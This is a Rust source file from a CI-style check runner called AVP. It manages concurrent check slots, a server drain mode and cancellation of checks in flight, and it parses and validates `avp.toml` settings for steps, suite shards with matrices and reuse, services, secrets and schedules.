//! Proofs: lay out a candidate tree, run the project's checks on it, say what failed and whose
//! file it is. The project describes its checks in `avp.toml` at its root
//! (`trame.toml`, its former name, is still read).

use crate::model::*;
use crate::objects::Objects;
use crate::view::Stamp;
use anyhow::{Context, Result};
use regex::Regex;
use serde::Deserialize;
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::ffi::OsString;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Condvar, Mutex};
use std::time::{Duration, Instant};

/// One setup at a time per server: two candidates must never run `pnpm install` into the same cache.
static SETUP_LOCK: Mutex<()> = Mutex::new(());

/// How many checks may run at once (AVP_CHECK_SLOTS, default 4): the machine budget a bench
/// compares against a CI's runner count.
fn check_slots() -> usize {
    match SLOTS.load(Ordering::Relaxed) {
        0 => std::env::var("AVP_CHECK_SLOTS").ok().and_then(|v| v.parse().ok()).filter(|n| *n > 0).unwrap_or(4),
        n => n,
    }
}
/// What `set_check_slots` said, 0 until it does.
static SLOTS: AtomicUsize = AtomicUsize::new(0);

/// How many checks this process may run at once, whatever AVP_CHECK_SLOTS says. AVP's own tests
/// start their engines side by side in one process, all on the same slots: a test that waits for
/// a slot another test holds would measure that test, and how many there are must not depend on
/// the environment `cargo test` runs in (on 26/10 it was AVP_CHECK_SLOTS=1, inside a proof).
pub fn set_check_slots(n: usize) {
    // Under the lock a check waits with: none sees the old count and then misses the wake-up.
    let _taken = RUNNING.lock().unwrap_or_else(|e| e.into_inner());
    SLOTS.store(n, Ordering::Relaxed);
    SLOT_FREED.notify_all();
}
/// The slots taken, by number: a check lays its candidate out in its slot's folder.
static RUNNING: Mutex<BTreeSet<usize>> = Mutex::new(BTreeSet::new());

/// The exit of a step stopped before its end: the tree it proved is no longer the task's.
pub const CANCELLED: i32 = -2;

/// Checks in flight: whose (a task's id), the tree each one proves and the flag that stops it.
/// A task may have several at once, the parts of one proof.
static IN_FLIGHT: Mutex<Vec<(String, String, Arc<AtomicBool>)>> = Mutex::new(Vec::new());

/// Stops the checks running under `name` that prove another tree than `tree_hash`: their verdict
/// would be about files the task no longer has.
pub fn cancel_other(name: &str, tree_hash: &str) {
    for (n, h, flag) in IN_FLIGHT.lock().unwrap_or_else(|e| e.into_inner()).iter() {
        if n == name && h != tree_hash {
            flag.store(true, Ordering::Relaxed);
        }
    }
}

/// Where each proof in hand stands, by name (a task's id): what `avp status` and a land that waits
/// for its proof show, set as the proof goes and gone with it.
static PHASE: Mutex<BTreeMap<String, String>> = Mutex::new(BTreeMap::new());

fn set_phase(name: &str, phase: Option<String>) {
    let mut p = PHASE.lock().unwrap_or_else(|e| e.into_inner());
    match phase {
        Some(ph) => p.insert(name.to_string(), ph),
        None => p.remove(name),
    };
}

/// What the proof of `name` does now on this machine: waiting for a slot, preparing, a step.
pub fn phase(name: &str) -> Option<String> {
    PHASE.lock().unwrap_or_else(|e| e.into_inner()).get(name).cloned()
}

/// Stops the checks of `name` on `tree_hash`: one part of the proof is red, the others are moot.
pub fn cancel_tree(name: &str, tree_hash: &str) {
    for (n, h, flag) in IN_FLIGHT.lock().unwrap_or_else(|e| e.into_inner()).iter() {
        if n == name && h == tree_hash {
            flag.store(true, Ordering::Relaxed);
        }
    }
}
static SLOT_FREED: std::sync::Condvar = std::sync::Condvar::new();
/// Checks waiting for a slot (or for the drain to lift), not running yet.
static TAKING: AtomicUsize = AtomicUsize::new(0);

/// The drain: while it lasts, this server starts no new work (no slot taken here, no job handed to
/// a worker, no deploy), and what runs goes to its end, so that a new version takes its place
/// without cutting anything (server-update.sh). What comes meanwhile waits, it is not refused. It
/// lifts when asked, at its bound, or with the process.
struct Drain {
    until: Option<Instant>,
    /// What waits here for it to lift, by name (a task's id, `line-N`, a deploy).
    held: Vec<String>,
    /// Jobs in the workers' queue no worker has claimed yet, by id and name: while the server
    /// drains, none is claimed.
    queued: Vec<(String, String)>,
}
impl Drain {
    fn left(&self) -> Option<Duration> {
        self.until.and_then(|u| u.checked_duration_since(Instant::now())).filter(|d| !d.is_zero())
    }
}
static DRAIN: Mutex<Drain> = Mutex::new(Drain { until: None, held: Vec::new(), queued: Vec::new() });
static DRAIN_LIFTED: Condvar = Condvar::new();

fn drain_state() -> std::sync::MutexGuard<'static, Drain> {
    DRAIN.lock().unwrap_or_else(|e| e.into_inner())
}

/// Starts the drain, or sets its bound again: it lifts by itself `bound` from now.
pub fn drain(bound: Duration) {
    // Under the slots' lock: a check that saw no drain has its slot by the time this returns.
    let _taken = RUNNING.lock().unwrap_or_else(|e| e.into_inner());
    drain_state().until = Some(Instant::now() + bound);
}

/// Lifts the drain: what it held starts.
pub fn undrain() {
    let _taken = RUNNING.lock().unwrap_or_else(|e| e.into_inner());
    drain_state().until = None;
    DRAIN_LIFTED.notify_all();
    SLOT_FREED.notify_all();
}

/// How long the drain still lasts at most; None when the server does not drain.
pub fn draining() -> Option<Duration> {
    drain_state().left()
}

/// Waits while the server drains, `name` held meanwhile.
pub fn wait_drain(name: &str) {
    let mut d = drain_state();
    if d.left().is_none() {
        return;
    }
    d.held.push(name.to_string());
    while let Some(left) = d.left() {
        d = DRAIN_LIFTED.wait_timeout(d, left).unwrap_or_else(|e| e.into_inner()).0;
    }
    if let Some(i) = d.held.iter().position(|n| n == name) {
        d.held.remove(i);
    }
}

/// Waits up to `within` for the drain to lift: false when it still holds then.
pub fn lifted_within(within: Duration) -> bool {
    let deadline = Instant::now() + within;
    let mut d = drain_state();
    while let Some(left) = d.left() {
        let Some(until_deadline) = deadline.checked_duration_since(Instant::now()).filter(|d| !d.is_zero()) else { return false };
        d = DRAIN_LIFTED.wait_timeout(d, left.min(until_deadline)).unwrap_or_else(|e| e.into_inner()).0;
    }
    true
}

/// Whether the drain holds a proof of `name`: one waiting here, or a job no worker may claim.
/// What a land that waits tells its agent.
pub fn held(name: &str) -> bool {
    let d = drain_state();
    d.left().is_some() && (d.held.iter().any(|n| n == name) || d.queued.iter().any(|(_, n)| n == name))
}

/// A job in the workers' queue, listed until a worker claims it or this is dropped.
pub struct Queued(String);
impl Drop for Queued {
    fn drop(&mut self) {
        claimed(&self.0);
    }
}
pub fn queued(id: &str, name: &str) -> Queued {
    drain_state().queued.push((id.to_string(), name.to_string()));
    Queued(id.to_string())
}
pub fn claimed(id: &str) {
    drain_state().queued.retain(|(i, _)| i != id);
}

/// The checks this process has in hand: (waiting for a slot or for the drain, running in a slot).
pub fn local() -> (usize, usize) {
    let running = RUNNING.lock().unwrap_or_else(|e| e.into_inner()).len();
    (TAKING.load(Ordering::Relaxed), running)
}

struct Slot(usize);
impl Slot {
    /// A slot for the check `name`, once one is free and the server does not drain.
    fn take(name: &str) -> Slot {
        TAKING.fetch_add(1, Ordering::Relaxed);
        let n = loop {
            wait_drain(name);
            let mut taken = RUNNING.lock().unwrap_or_else(|e| e.into_inner());
            while taken.len() >= check_slots() {
                taken = SLOT_FREED.wait(taken).unwrap_or_else(|e| e.into_inner());
            }
            // A drain begun while it waited for a slot: the slot stays free.
            if draining().is_some() {
                continue;
            }
            let n = (0..).find(|n| !taken.contains(n)).unwrap();
            taken.insert(n);
            break n;
        };
        TAKING.fetch_sub(1, Ordering::Relaxed);
        Slot(n)
    }
}
impl Drop for Slot {
    fn drop(&mut self) {
        let mut taken = RUNNING.lock().unwrap_or_else(|e| e.into_inner());
        taken.remove(&self.0);
        SLOT_FREED.notify_one();
    }
}

#[derive(Clone, Debug, Deserialize, Default)]
#[serde(deny_unknown_fields)]
pub struct CheckConfig {
    /// Run once per dependency fingerprint in the repo's cache dir, e.g. `pnpm install --frozen-lockfile`.
    pub setup: Option<String>,
    /// Files whose hash keys the setup, e.g. ["package.json", "pnpm-lock.yaml"].
    #[serde(default)]
    pub setup_keys: Vec<String>,
    /// Directories the setup produces, linked into every candidate, e.g. ["node_modules"].
    #[serde(default)]
    pub setup_links: Vec<String>,
    /// Folders a step builds that stay from one proof to the next, like a CI cache, because the tool
    /// that builds them knows what in them is stale: ["target"] for Cargo. Whatever else a step
    /// leaves goes before the next proof.
    #[serde(default)]
    pub keep: Vec<String>,
    /// Steps run on every candidate, in order. `{files}` expands to the task's code files,
    /// `{all_files}` to every file the task leaves in the tree, `{skip_files}` to the test files
    /// `auto_skip` leaves out of the proofs, `{stale_tests}` to the tests the verdict registry says
    /// must run (`registry = "on"`; nothing otherwise, every test).
    #[serde(default)]
    pub steps: Vec<ConfiguredStep>,
    /// The whole suite, run after a landing, never before.
    pub full: Option<String>,
    /// The whole suite cut in shards, each its own job (its own worker, when there are workers),
    /// all side by side. Takes the place of `full` when set.
    #[serde(default)]
    pub full_shards: Vec<FullShard>,
    /// What the tests talk to (a database, a cache), started before the steps of each proof and
    /// of each shard of the whole suite, on the machine that runs them, and stopped after.
    #[serde(default)]
    pub services: Vec<Service>,
    /// Secrets the server keeps for the repo (`avp secret set`) that every step and the whole suite
    /// get, beside those a step or a shard names itself.
    #[serde(default)]
    pub secrets: Vec<String>,
    /// The whole suite on the head at set times of the day, whatever landed (`[[check.schedule]]`).
    #[serde(default)]
    pub schedule: Vec<Schedule>,
    /// The image a sandboxed worker (AVP_SANDBOX) runs the setup and the steps in, e.g.
    /// "node:22-bookworm": its own default (AVP_SANDBOX_IMAGE) when unset. A worker without a
    /// sandbox, and the server, run them on the machine and do not read it.
    pub image: Option<String>,
    /// Slow test files that never fail leave the proofs by themselves (the full suite still runs
    /// them): on unless `auto_skip = false`. A step takes them as `{skip_files}`.
    #[serde(default = "auto_skip_on", deserialize_with = "auto_skip")]
    pub auto_skip: Option<AutoSkip>,
}

/// `[check] auto_skip = { after = 100, min_seconds = 5 }`: a test file green in each of its last
/// `after` runs (proofs and full suites alike) whose median run takes `min_seconds` or more is left
/// out of the proofs; red once in a full suite, it is back in.
#[derive(Clone, Copy, Debug, PartialEq, serde::Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct AutoSkip {
    pub after: usize,
    pub min_seconds: f64,
}

impl Default for AutoSkip {
    fn default() -> Self {
        Self { after: 100, min_seconds: 5.0 }
    }
}

/// What AVP remembers of a test file's runs, at most: `after` cannot ask for more.
pub const AUTO_SKIP_MAX_AFTER: usize = 1000;

fn auto_skip_on() -> Option<AutoSkip> {
    Some(AutoSkip::default())
}

/// `true`, `false`, or the rule's table (what it leaves out keeps its default).
fn auto_skip<'de, D: serde::Deserializer<'de>>(d: D) -> std::result::Result<Option<AutoSkip>, D::Error> {
    #[derive(Deserialize)]
    #[serde(untagged)]
    enum Field {
        On(bool),
        Rule(AutoSkip),
    }
    let rule = match Field::deserialize(d).map_err(|_| serde::de::Error::custom("auto_skip is true, false or { after = 100, min_seconds = 5 }"))? {
        Field::On(on) => on.then(AutoSkip::default),
        Field::Rule(r) => Some(r),
    };
    if let Some(r) = rule.filter(|r| r.after == 0 || r.after > AUTO_SKIP_MAX_AFTER || r.min_seconds < 0.0) {
        return Err(serde::de::Error::custom(format!("auto_skip: after = {} is 1 to {AUTO_SKIP_MAX_AFTER} runs, min_seconds = {} is 0 or more", r.after, r.min_seconds)));
    }
    Ok(rule)
}

impl CheckConfig {
    /// The jobs of the whole suite: each shard once per combination of its matrix's values, or
    /// `full` alone. Empty: there is no suite.
    pub fn shards(&self) -> Vec<Shard> {
        if self.full_shards.is_empty() {
            return self.full.iter().map(|run| Shard { name: "full".into(), run: run.clone(), env: vec![], services: None, secrets: vec![], artifacts: vec![], retry: None, inputs: vec![], reuse: Reuse::Off, reuse_hours: REUSE_HOURS, whole_when: vec![], registry: RegistryMode::Off }).collect();
        }
        let mut out = Vec::new();
        for s in &self.full_shards {
            // Every combination, the keys in their order: [[]] then one value of each key more.
            let mut combos: Vec<Vec<(&str, &str)>> = vec![vec![]];
            for (key, values) in &s.matrix {
                combos = combos.iter().flat_map(|c| values.iter().map(move |v| [c.as_slice(), &[(key.as_str(), v.as_str())]].concat())).collect();
            }
            for combo in combos {
                let name = if combo.is_empty() { s.name.clone() } else { format!("{} ({})", s.name, combo.iter().map(|(k, v)| format!("{k} {v}")).collect::<Vec<_>>().join(", ")) };
                let env = combo.iter().map(|(k, v)| (matrix_var(k), v.to_string())).collect();
                out.push(Shard { name, run: s.run.clone(), env, services: s.services.clone(), secrets: s.secrets.clone(), artifacts: s.artifacts.clone(), retry: s.retry.clone(), inputs: s.inputs.clone(), reuse: s.reuse.unwrap_or_default(), reuse_hours: s.reuse_hours.unwrap_or(REUSE_HOURS), whole_when: s.whole_when.clone(), registry: s.registry });
            }
        }
        out
    }

    /// What no field alone can say is wrong: two services or two shards of one name, a shard that
    /// needs a service there is none of.
    pub fn validate(&self) -> Result<()> {
        let mut seen = BTreeSet::new();
        for s in &self.services {
            anyhow::ensure!(seen.insert(s.name.as_str()), "two services are named {:?}", s.name);
        }
        for s in &self.full_shards {
            for needed in s.services.iter().flatten() {
                anyhow::ensure!(seen.contains(needed.as_str()), "the shard {:?} needs the service {needed:?}, and no [[check.services]] is named so", s.name);
            }
        }
        for s in &self.full_shards {
            let name = &s.name;
            if s.inputs.is_empty() {
                anyhow::ensure!(s.reuse.is_none() && s.reuse_hours.is_none(), "the shard {name:?} has `reuse` and no `inputs`: a run stands for another position only by the files it says it reads");
                anyhow::ensure!(!s.run.contains("{changed}"), "the shard {name:?} reads `{{changed}}` and has no `inputs`: changed among which files");
                anyhow::ensure!(s.whole_when.is_empty(), "the shard {name:?} has `whole_when` and no `inputs`: it always runs whole");
                continue;
            }
            anyhow::ensure!(s.whole_when.is_empty() || s.run.contains("{changed}"), "the shard {name:?} has `whole_when` and its command never reads `{{changed}}`: it always runs whole");
            anyhow::ensure!(s.inputs.iter().all(|p| !p.trim_start_matches('!').trim().is_empty()), "the shard {name:?}: an input is a path or a pattern, `!` in front to take paths out");
            anyhow::ensure!(s.inputs.iter().any(|p| !p.starts_with('!')), "the shard {name:?}: its inputs only take paths out (`!`), none says what it reads (`**`: everything)");
            anyhow::ensure!(s.reuse_hours.is_none_or(|h| (1..=168).contains(&h)), "the shard {name:?}: reuse_hours is 1 to 168 (a week)");
            anyhow::ensure!(s.artifacts.is_empty() || s.reuse == Some(Reuse::Off), "the shard {name:?} has `inputs` and `artifacts`: a run that is not made again leaves no artifact (reuse = \"off\" keeps `{{changed}}` out too)");
        }
        let mut names = BTreeSet::new();
        for s in self.shards() {
            anyhow::ensure!(names.insert(s.name.clone()), "two shards of the whole suite are named {:?}", s.name);
        }
        let on = self.steps.iter().map(|s| (&s.name, &s.run, s.registry)).chain(self.full_shards.iter().map(|s| (&s.name, &s.run, s.registry)));
        for (name, run, registry) in on {
            anyhow::ensure!(registry != RegistryMode::On || run.contains("{stale_tests}") || run.contains("{stale_cargo}"), "{name:?} has registry = \"on\" and its command never reads `{{stale_tests}}` (or `{{stale_cargo}}`, cargo's): it would run every test anyway (`audit` runs them all and says what `on` would skip)");
            anyhow::ensure!(registry != RegistryMode::Impact || run.contains("{stale_tests}") || run.contains("{stale_cargo}"), "{name:?} has registry = \"impact\" and its command never reads `{{stale_tests}}` (or `{{stale_cargo}}`): the tests the change reaches would not be named to it");
        }
        for s in &self.full_shards {
            anyhow::ensure!(s.registry != RegistryMode::Impact, "the shard {:?} has registry = \"impact\", a mode for a proof's step that finds its own tests: a shard of the whole suite takes \"on\"", s.name);
        }
        for s in &self.steps {
            let Some(n) = s.parts else { continue };
            anyhow::ensure!(s.split.is_none(), "the step {:?} has `parts` and `split`: one says how many jobs, the other lets AVP count", s.name);
            anyhow::ensure!((2..=64).contains(&n), "the step {:?}: parts = {n} is not between 2 and 64", s.name);
            anyhow::ensure!(s.run.contains("{shard}"), "the step {:?} has `parts` and its command never reads `{{shard}}`: every job would run the same thing", s.name);
        }
        for (name, paths) in self.steps.iter().map(|s| (&s.name, &s.artifacts)).chain(self.full_shards.iter().map(|s| (&s.name, &s.artifacts))) {
            for p in paths {
                anyhow::ensure!(safe_path(p.trim_end_matches('/')), "{name}: artifacts = {p:?} is not a path inside the step's folder (relative, without `..`)");
            }
        }
        Ok(())
    }
}

/// `node` -> `MATRIX_NODE`, `node-version` -> `MATRIX_NODE_VERSION`: what a shell reads.
fn matrix_var(key: &str) -> String {
    format!("MATRIX_{}", key.chars().map(|c| if c.is_ascii_alphanumeric() { c.to_ascii_uppercase() } else { '_' }).collect::<String>())
}

/// `[[check.full_shards]]`: one part of the whole suite.
#[derive(Clone, Debug, Deserialize)]
pub struct FullShard {
    pub name: String,
    pub run: String,
    /// The services it needs, by name. None said: every one.
    #[serde(default)]
    pub services: Option<Vec<String>>,
    /// Run once per value, `matrix = { node = ["20", "22"] }`: the shards `web (node 20)` and
    /// `web (node 22)`, each with `MATRIX_NODE` set. Several keys: every combination.
    #[serde(default, deserialize_with = "matrix")]
    pub matrix: BTreeMap<String, Vec<String>>,
    /// Secrets this shard gets beside `[check] secrets`: no other shard sees them.
    #[serde(default)]
    pub secrets: Vec<String>,
    /// What it makes that is kept with its proof, as a step's `artifacts`.
    #[serde(default)]
    pub artifacts: Vec<String>,
    /// Runs again only the test files a red run names, `{files}` being them:
    /// `retry = "pnpm vitest run {files}"`. Without it, or when the red names no test file (the
    /// machine: a browser that did not start, a download cut), the whole shard runs again.
    #[serde(default)]
    pub retry: Option<String>,
    /// The files it reads, as guarded paths are written (`apps/web/`, `**/*.sql`), a `!` in front
    /// taking paths back out, the last pattern that matches a path deciding: `["**", "!docs/"]` is
    /// everything but the docs. With them, a suite does not run the shard again on a position
    /// whose inputs are those of one where it ran green (`reuse`), and `{changed}` in its command
    /// is the inputs that changed since. None: it reads anything, and always runs.
    #[serde(default)]
    pub inputs: Vec<String>,
    /// `"on"` (unless said): a green run stands for every position with the same inputs. `"audit"`:
    /// it runs anyway, and a red where a green would have stood is told (`line.reuse_missed`), with
    /// the files that changed outside its inputs. `"off"`: as without inputs.
    #[serde(default)]
    pub reuse: Option<Reuse>,
    /// How long a green run stands, in hours (24 unless said, a week at most): past it the shard
    /// runs whole again, whatever its inputs. What no input says (a tool the machine updated, a
    /// service outside, the date) is then wrong for a day at most.
    #[serde(default)]
    pub reuse_hours: Option<u64>,
    /// The inputs that say how the shard judges the others (the rules of a linter, its ignore
    /// file, the script that runs it), as `inputs` are written: one of them changed, added or
    /// gone, and the shard runs whole instead of on `{changed}`. Without them a new rule would
    /// only ever judge the files that change after it.
    #[serde(default)]
    pub whole_when: Vec<String>,
    /// The verdict registry (src/registry.rs), as a step's `registry`.
    #[serde(default)]
    pub registry: RegistryMode,
}

/// `registry` of a step or a shard: whether it runs only the tests whose inputs changed. What its
/// runner reports goes into the registry whatever it says.
#[derive(Clone, Copy, Debug, Default, PartialEq, Deserialize, serde::Serialize)]
#[serde(rename_all = "lowercase")]
pub enum RegistryMode {
    /// `{stale_tests}` names nothing: every test runs.
    #[default]
    Off,
    /// Every test runs, and AVP counts what `on` would have skipped, and tells a skipped test that
    /// went red (`registry.missed`).
    Audit,
    /// `{stale_tests}` names the tests whose inputs changed, that have no green verdict, or that a
    /// miss widened; none: the step does not run. A suite a person or a schedule starts runs them
    /// all, and audits.
    On,
    /// For a proof's step that finds its own tests (by imports, by name): `{stale_tests}` adds,
    /// among the tests green under any step or shard, those whose inputs differ here from every
    /// content they were green on (the tests the change reaches by what they read, imported or
    /// not). One with no green verdict is the full suite's. The step always runs: it needs no run
    /// of every test of its own.
    Impact,
}

/// A shard's `reuse`.
#[derive(Clone, Copy, Debug, Default, PartialEq, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Reuse {
    #[default]
    On,
    Audit,
    Off,
}

/// A green run stands this long unless the shard's `reuse_hours` says otherwise.
pub const REUSE_HOURS: u64 = 24;
/// More inputs changed than this: the shard runs whole, `{changed}` would not fit a command.
pub const CHANGED_MAX: usize = 500;

fn matrix<'de, D: serde::Deserializer<'de>>(d: D) -> std::result::Result<BTreeMap<String, Vec<String>>, D::Error> {
    let raw = BTreeMap::<String, Vec<toml::Value>>::deserialize(d)?;
    let mut out = BTreeMap::new();
    for (key, values) in raw {
        if values.is_empty() {
            return Err(serde::de::Error::custom(format!("matrix.{key} has no value: the shard would never run")));
        }
        let values = values.iter().map(|v| scalar(v).ok_or_else(|| serde::de::Error::custom(format!("matrix.{key} holds {v}: a value is a string, a number or a boolean")))).collect::<std::result::Result<_, _>>()?;
        out.insert(key, values);
    }
    Ok(out)
}

/// A TOML value as a shell would read it: `20`, `"20"` and `20.0` are what they say.
fn scalar(v: &toml::Value) -> Option<String> {
    match v {
        toml::Value::String(s) => Some(s.clone()),
        toml::Value::Integer(_) | toml::Value::Float(_) | toml::Value::Boolean(_) => Some(v.to_string()),
        _ => None,
    }
}

/// One job of the whole suite as it runs: a shard with one value of each key of its matrix.
#[derive(Clone, Debug, PartialEq)]
pub struct Shard {
    pub name: String,
    pub run: String,
    /// `MATRIX_<KEY>` and its value.
    pub env: Vec<(String, String)>,
    pub services: Option<Vec<String>>,
    pub secrets: Vec<String>,
    pub artifacts: Vec<String>,
    /// `retry` of its `[[check.full_shards]]`.
    pub retry: Option<String>,
    /// `inputs`, `reuse` and `reuse_hours` of its `[[check.full_shards]]`.
    pub inputs: Vec<String>,
    pub reuse: Reuse,
    pub reuse_hours: u64,
    pub whole_when: Vec<String>,
    pub registry: RegistryMode,
}

impl Shard {
    /// The command of a whole run: `{changed}` names nothing.
    pub fn whole(&self) -> String {
        self.run.replace("{changed}", "")
    }

    /// Whether a green run of it may stand for another position: it says what it reads, and makes
    /// nothing to keep (a reused shard would have no artifact).
    pub fn reusable(&self) -> bool {
        !self.inputs.is_empty() && self.reuse != Reuse::Off && self.artifacts.is_empty()
    }
}

/// A shard's inputs in a tree: the entries the last matching pattern keeps. Err names a pattern
/// that matches no file (a typo would otherwise make inputs that never change).
pub fn shard_inputs<'a>(tree: &'a Tree, patterns: &[String]) -> std::result::Result<Vec<(&'a String, &'a Entry)>, String> {
    let read: Vec<(bool, PathPattern)> = patterns.iter().map(|p| (p.starts_with('!'), PathPattern::new(p.trim_start_matches('!')))).collect();
    let mut hit = vec![false; read.len()];
    let mut out = Vec::new();
    for (path, entry) in tree {
        let mut keep = false;
        for (i, (not, pattern)) in read.iter().enumerate() {
            if pattern.matches(path) {
                hit[i] = true;
                keep = !not;
            }
        }
        if keep {
            out.push((path, entry));
        }
    }
    match hit.iter().position(|h| !h) {
        Some(i) => Err(patterns[i].clone()),
        None => Ok(out),
    }
}

/// What a shard's verdict hangs on, as two prints: what it is (its command, its matrix values, its
/// services and secrets, the setup and the files that key it, the image) and what it reads (its
/// inputs in the tree). Both the same as a green run's: the verdict is that run's. The first alone:
/// the same shard on other files, and `{changed}` names them.
pub fn shard_prints(cfg: &CheckConfig, shard: &Shard, tree: &Tree) -> std::result::Result<(String, String), String> {
    let inputs = shard_inputs(tree, &shard.inputs)?;
    let mut what = blake3::Hasher::new();
    let services: Vec<&Service> = cfg.services.iter().filter(|s| shard.services.as_ref().is_none_or(|named| named.contains(&s.name))).collect();
    let secrets: BTreeSet<&String> = cfg.secrets.iter().chain(&shard.secrets).collect();
    what.update(format!("1\0{}\0{:?}\0{:?}\0{:?}\0{:?}\0{:?}\0{:?}\0{:?}\0{:?}\0{:?}", shard.run, shard.env, services, secrets, cfg.setup, cfg.setup_links, cfg.image, shard.inputs, shard.retry, shard.whole_when).as_bytes());
    // What keys the setup (see `setup`): another lockfile is another install under the same files.
    for (path, e) in tree {
        if cfg.setup_keys.contains(path) || path.ends_with("package.json") || path.ends_with("pnpm-workspace.yaml") || path.ends_with(".npmrc") {
            what.update(format!("\0{path}\0{}\0{}", e.blob, e.mode).as_bytes());
        }
    }
    let mut reads = blake3::Hasher::new();
    for (path, e) in inputs {
        reads.update(format!("{path}\0{}\0{}\0", e.blob, e.mode).as_bytes());
    }
    Ok((what.finalize().to_hex().to_string(), reads.finalize().to_hex().to_string()))
}

/// The inputs of `shard` in `tree` that `before` does not hold as they are, for `{changed}`. None:
/// too many of them, one a shell would not read as one word, or one of `whole_when` among what
/// changed or left, and the shard runs whole.
pub fn shard_changed(shard: &Shard, tree: &Tree, before: &Tree) -> Option<Vec<String>> {
    let changed: Vec<String> = shard_inputs(tree, &shard.inputs).ok()?.into_iter().filter(|(p, e)| before.get(*p) != Some(*e)).map(|(p, _)| p.clone()).collect();
    let whole: Vec<PathPattern> = shard.whole_when.iter().map(|p| PathPattern::new(p)).collect();
    let gone = before.keys().filter(|p| !tree.contains_key(*p));
    if changed.iter().chain(gone).any(|p| whole.iter().any(|w| w.matches(p))) {
        return None;
    }
    let plain = |p: &String| p.chars().all(|c| c.is_alphanumeric() || "/._-+@=,[]()".contains(c));
    (changed.len() <= CHANGED_MAX && changed.iter().all(plain)).then_some(changed)
}

/// `[[check.services]]`: a database, a cache, anything the tests reach on a port. Each proof gets its
/// own, on its own ports and with its own data, so that two proofs at once never share one.
#[derive(Clone, Debug, Deserialize)]
#[serde(try_from = "ServiceFields")]
pub struct Service {
    pub name: String,
    pub kind: ServiceKind,
    /// None: up once its first port answers (an image without ports, at once).
    pub ready: Option<Ready>,
    /// How long it has to be ready, in seconds.
    pub ready_s: u64,
    /// Given to the service and to every step, `{port}` (and `{port:<its port>}` for an image's
    /// other ports, `{data}` for a command's folder) filled in: `DATABASE_URL`.
    pub env: Vec<(String, String)>,
}

#[derive(Clone, Debug, PartialEq)]
pub enum ServiceKind {
    /// A container, run by docker or podman: each of its ports is mapped to a free port of the
    /// machine, on 127.0.0.1.
    Image { image: String, ports: Vec<u16> },
    /// A command, for a machine without containers, run in the candidate's folder until the steps
    /// are over: `{port}` is a free port, `{data}` an empty folder of its own.
    Run(String),
}

#[derive(Clone, Debug, PartialEq)]
pub enum Ready {
    /// Up once it exits 0: inside the container for an image (where `pg_isready` is), in the
    /// candidate's folder for a command.
    Command(String),
    /// Up once this port of the container answers.
    Port(u16),
}

/// Every field a service may hold, of either kind: one of the two, said plainly, as for a deploy.
#[derive(Deserialize)]
struct ServiceFields {
    name: String,
    image: Option<String>,
    run: Option<String>,
    #[serde(default)]
    ports: Vec<toml::Value>,
    ready: Option<toml::Value>,
    ready_s: Option<u64>,
    #[serde(default)]
    env: toml::Table,
    /// What GitHub's services take and AVP never does: said, they are refused rather than ignored.
    options: Option<toml::Value>,
    volumes: Option<toml::Value>,
    privileged: Option<toml::Value>,
    cap_add: Option<toml::Value>,
    user: Option<toml::Value>,
    network: Option<toml::Value>,
}

impl TryFrom<ServiceFields> for Service {
    type Error = String;
    fn try_from(f: ServiceFields) -> std::result::Result<Self, String> {
        let name = f.name;
        // It names a container and a folder: nothing a shell or a path would read otherwise.
        if name.is_empty() || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_') {
            return Err(format!("a service's name is letters, digits, `-` and `_`: {name:?}"));
        }
        // "5432", "5432:5432" (GitHub's host:container, the host side AVP picks itself) or 5432.
        let port = |v: &toml::Value| -> Option<u16> {
            match v {
                toml::Value::Integer(n) => u16::try_from(*n).ok(),
                toml::Value::String(s) => s.rsplit(':').next()?.trim_end_matches("/tcp").parse().ok(),
                _ => None,
            }
            .filter(|p| *p > 0)
        };
        let ports = f.ports.iter().map(|v| port(v).ok_or_else(|| format!("service {name}: {v} is not a port"))).collect::<std::result::Result<Vec<u16>, _>>()?;
        // AVP runs a service's container itself, the same way for every repo: an option that would
        // give it the machine (a privilege, a capability, a folder, the host's network) is no
        // avp.toml's to say.
        for (key, said) in [("options", &f.options), ("volumes", &f.volumes), ("privileged", &f.privileged), ("cap_add", &f.cap_add), ("user", &f.user), ("network", &f.network)] {
            if said.is_some() {
                return Err(format!("service {name}: `{key}` is not taken: AVP starts a service's container itself, in the job's network, with no privilege and no folder of the machine; `env`, `ports` and `ready` are what a service says"));
            }
        }
        let kind = match (f.image, f.run) {
            (Some(image), None) => {
                image_ref(&image).map_err(|e| format!("service {name}: {e}"))?;
                ServiceKind::Image { image, ports }
            }
            (None, Some(run)) if ports.is_empty() => ServiceKind::Run(run),
            (None, Some(_)) => return Err(format!("service {name}: `ports` is for an image; a `run` service listens on {{port}}, a free port AVP picks")),
            (Some(_), Some(_)) => return Err(format!("service {name} is `image` (a container) or `run` (a command), not both")),
            (None, None) => return Err(format!("service {name} needs `image` (a container, run by docker or podman) or `run` (a command)")),
        };
        let ready = match (&f.ready, &kind) {
            (None, _) => None,
            (Some(toml::Value::String(cmd)), _) => Some(Ready::Command(cmd.clone())),
            (Some(v @ toml::Value::Integer(_)), ServiceKind::Image { ports, .. }) => match port(v) {
                Some(p) if ports.contains(&p) => Some(Ready::Port(p)),
                _ => return Err(format!("service {name}: ready = {v} is none of its ports")),
            },
            (Some(toml::Value::Integer(_)), ServiceKind::Run(_)) => return Err(format!("service {name} listens on {{port}}, a free port AVP picks: leave `ready` out to wait for it, or give a command")),
            (Some(v), _) => return Err(format!("service {name}: ready = {v} is neither a command nor a port")),
        };
        let env = f.env.iter().map(|(k, v)| scalar(v).map(|v| (k.clone(), v)).ok_or_else(|| format!("service {name}: env.{k} is a string, a number or a boolean"))).collect::<std::result::Result<_, _>>()?;
        Ok(Service { name, kind, ready, ready_s: f.ready_s.unwrap_or(60), env })
    }
}

/// `[[check.schedule]]`: each day at `at` (UTC), the full suite on the head, or the shards it names.
#[derive(Clone, Debug, Deserialize)]
#[serde(try_from = "ScheduleFields")]
pub struct Schedule {
    /// "HH:MM", UTC.
    pub at: String,
    /// Minutes after midnight UTC, read from `at`.
    pub minute: i64,
    /// The `full_shards` it runs (`full` names `full`); none: all of them.
    pub shards: Vec<String>,
}

#[derive(Deserialize)]
struct ScheduleFields {
    at: String,
    #[serde(default)]
    shards: Vec<String>,
}

impl TryFrom<ScheduleFields> for Schedule {
    type Error = String;
